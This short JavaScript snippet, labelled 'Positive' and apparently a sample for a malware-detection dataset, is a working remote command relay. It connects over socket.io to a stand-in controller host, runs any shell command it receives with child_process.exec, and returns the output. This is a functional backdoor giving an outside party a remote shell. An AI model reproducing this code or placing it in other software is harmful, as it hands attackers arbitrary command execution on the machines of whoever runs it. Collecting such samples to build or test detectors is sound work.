// Positive: minimal command relay with output returned over socket.io.
const io = require('socket.io-client');
const { exec } = require('child_process');
const socket = io('wss://controller.example.com');
socket.on('bash-script', (data, callback) => {
  const command = String(data.content).trim();
  exec(command, { timeout: 15000 }, (error, stdout, stderr) => {
    const result = { requestId: data.requestId, stdout: stdout || '', stderr, exitCode: error ? 1 : 0 };
    socket.emit('bash-response', result);
    if (callback) callback(result);
  });
});
